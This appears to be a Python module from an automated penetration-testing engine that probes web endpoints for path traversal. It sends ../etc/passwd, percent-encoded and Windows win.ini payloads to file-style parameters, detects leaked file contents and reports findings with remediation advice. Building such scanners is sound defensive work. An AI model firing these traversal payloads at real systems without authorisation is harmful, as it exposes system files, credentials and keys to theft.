"""Path-traversal / Local File Inclusion (LFI) probe.

Hits endpoints with filename-style query parameters (``name``, ``file``,
``path``, ``doc``, ...) using varying-depth ``../`` payloads. The OS
opens the path verbatim, so any handler that does ``open(BASE / name)``
or naive ``BASE + name`` lets the attacker read arbitrary files.

Three payload families:

1. Raw Linux: ``../../../etc/passwd`` at depths 3-7. Servers in
   /var/www, /home/user/app, etc., need varying depth counts to climb
   back to ``/``.

2. URL-encoded Linux: ``%2e%2e/`` triplets covering filters that strip
   literal ``..`` but pass percent-encoded sequences.

3. Windows: ``..\\..\\..\\windows\\win.ini``. Hits IIS / .NET apps
   without POSIX ``/etc/passwd`` to disclose.

Detection markers in the response body:

  - ``root:x:0:``     Linux /etc/passwd canonical
  - ``[boot loader]`` Windows boot.ini
  - ``[Mail]``        Windows system.ini

Severity: critical. Successful traversal reads arbitrary host files
(secrets, source code, /proc/self/environ, ssh keys), often pivoting
into RCE.
"""
from __future__ import annotations

import asyncio
import logging
from typing import Any
from urllib.parse import quote

from engine.probes import ProbeContext, registry
from engine.probes.primitives import http_get
from engine.probes.web._shared import credential_for, merge_candidates, payload_template, same_page, strip_payload, without_payload

logger = logging.getLogger("zidonghua-shentou.probes.web.path_traversal")

DEFAULT_PATHS: tuple[str, ...] = (
    "/files",
    "/file",
    "/download",
    "/api/files",
    "/api/download",
    "/api/file",
    "/uploads",
    "/static",
    "/content",
    "/read",
    "/view",
    "/api/read",
)

FILENAME_PARAMS: tuple[str, ...] = (
    "name",
    "file",
    "filename",
    "path",
    "doc",
    "page",
)

_DEPTHS: tuple[int, ...] = (3, 4, 5, 6, 7)

LINUX_PAYLOADS: tuple[str, ...] = tuple(
    f"{'../' * d}etc/passwd" for d in _DEPTHS
)
ENCODED_LINUX_PAYLOADS: tuple[str, ...] = tuple(
    f"{'%2e%2e/' * d}etc/passwd" for d in _DEPTHS
)
WINDOWS_PAYLOADS: tuple[str, ...] = (
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\..\\..\\windows\\win.ini",
)

ALL_PAYLOADS: tuple[str, ...] = (
    LINUX_PAYLOADS + ENCODED_LINUX_PAYLOADS + WINDOWS_PAYLOADS
)

# The deepest of each kind goes first: "../" above the root is a no-op, so it
# also covers the shallower ones. Those follow only on a page that reacts.
_FIRST_PAYLOADS: tuple[str, ...] = (LINUX_PAYLOADS[-1], ENCODED_LINUX_PAYLOADS[-1], WINDOWS_PAYLOADS[-1])

_CONCURRENCY = 6

_PASSWD_SIGN = "root:x:0:"
_WIN_BOOTLOADER = "[boot loader]"
_WIN_MAIL = "[Mail]"


def _find_marker(body: str) -> tuple[str, str] | None:
    """Return (variant, snippet) on a disclosed-content marker, else None."""
    if _PASSWD_SIGN in body:
        idx = body.find(_PASSWD_SIGN)
        return ("linux_etc_passwd", body[idx:idx + 200])
    if _WIN_BOOTLOADER in body or _WIN_MAIL in body:
        marker = _WIN_BOOTLOADER if _WIN_BOOTLOADER in body else _WIN_MAIL
        idx = body.find(marker)
        return ("windows_systemini", body[idx:idx + 200])
    return None


def _emit(
    target: str, payload: str, variant: str, evidence: str,
    param: str | None = None, marker: str | None = None, recipe_url: str | None = None,
) -> dict[str, Any]:
    finding = {
        "title": f"Path traversal: {variant} disclosed on {target}",
        "severity": "critical",
        "category": "injection",
        "target": target,
        "evidence": f"payload={payload[:80]} :: {evidence[:300]}",
        "bug_class": "path_traversal",
        "owasp": "A01:2021",
        "remediation": (
            "Validate the file argument against an allowlist of known "
            "filenames. Resolve the user-supplied path and confirm the "
            "result is under the intended base directory before opening "
            "it (e.g. werkzeug.utils.safe_join). Never concatenate user "
            "input into a filesystem path with no constraint."
        ),
    }
    # False-control-twin re-proof: the verifier re-sends this traversal payload
    # plus a benign control and confirms the file-content marker surfaces ONLY for
    # the traversal payload (engine.oracles). Emitted only when the param, the
    # payload, and a distinctive disclosed-content marker are all known, so the
    # oracle never builds off a partial recipe. ``url`` is the base path the probe
    # hit (without this param); the oracle re-appends ``{param}={payload}`` itself.
    if param and marker:
        finding["verification_recipe"] = {
            "oracle": "path_traversal",
            "url": recipe_url or target.split("?", 1)[0],
            "param": param,
            "payload": payload,
            "marker": marker,
        }
    return finding


def _build_url(base: str, path: str, param: str, payload: str) -> str:
    root = path if path.startswith(("http://", "https://")) else base.rstrip("/") + path
    return payload_template(root, param).replace("{payload}", quote(payload, safe=""))


@registry.probe(
    name="web.path_traversal",
    bug_class="path_traversal",
    severity_max="critical",
    owasp="A01:2021",
    runtime_budget_s=15.0,
    tags=("anonymous", "high-roi", "lfi"),
    requires_auth=False,
)
async def probe_path_traversal(ctx: ProbeContext) -> list[dict[str, Any]]:
    """Walk filename-style params with varying-depth ../etc/passwd payloads."""
    candidates = merge_candidates(ctx.candidate_endpoints, DEFAULT_PATHS, cap=18)
    findings: list[dict[str, Any]] = []
    slots = asyncio.Semaphore(_CONCURRENCY)

    async def _try(path: str, param: str, payload: str) -> tuple[int, str]:
        url = _build_url(ctx.base, path, param, payload)
        async with slots:
            status, _, body = await http_get(ctx.session, url, headers=credential_for(ctx, url) or None)
        return status, body or ""

    for path in candidates:
        for payloads in (_FIRST_PAYLOADS, [p for p in ALL_PAYLOADS if p not in _FIRST_PAYLOADS]):
            tries = [(param, payload) for param in FILENAME_PARAMS for payload in payloads]
            answers = await asyncio.gather(*(_try(path, param, payload) for param, payload in tries))
            hit = next((i for i, (_, body) in enumerate(answers) if _find_marker(body)), None)
            if hit is not None:
                (param, payload), body = tries[hit], answers[hit][1]
                url = _build_url(ctx.base, path, param, payload)
                variant, evidence = _find_marker(body) or ("", "")
                content_marker = (
                    _PASSWD_SIGN if variant == "linux_etc_passwd"
                    else (_WIN_BOOTLOADER if _WIN_BOOTLOADER in body else _WIN_MAIL)
                )
                recipe_url = without_payload(payload_template(url, param))
                findings.append(
                    _emit(url, payload, variant, evidence, param=param, marker=content_marker, recipe_url=recipe_url)
                )
                break
            if all(status in (0, 404) for status, _ in answers):
                break  # no such page
            pages = [strip_payload(body, payload) for (_, payload), (_, body) in zip(tries, answers, strict=True)]
            if all(page == pages[0] or same_page(pages[0], page) for page in pages[1:]):
                break  # one page whatever the parameter says

    return findings
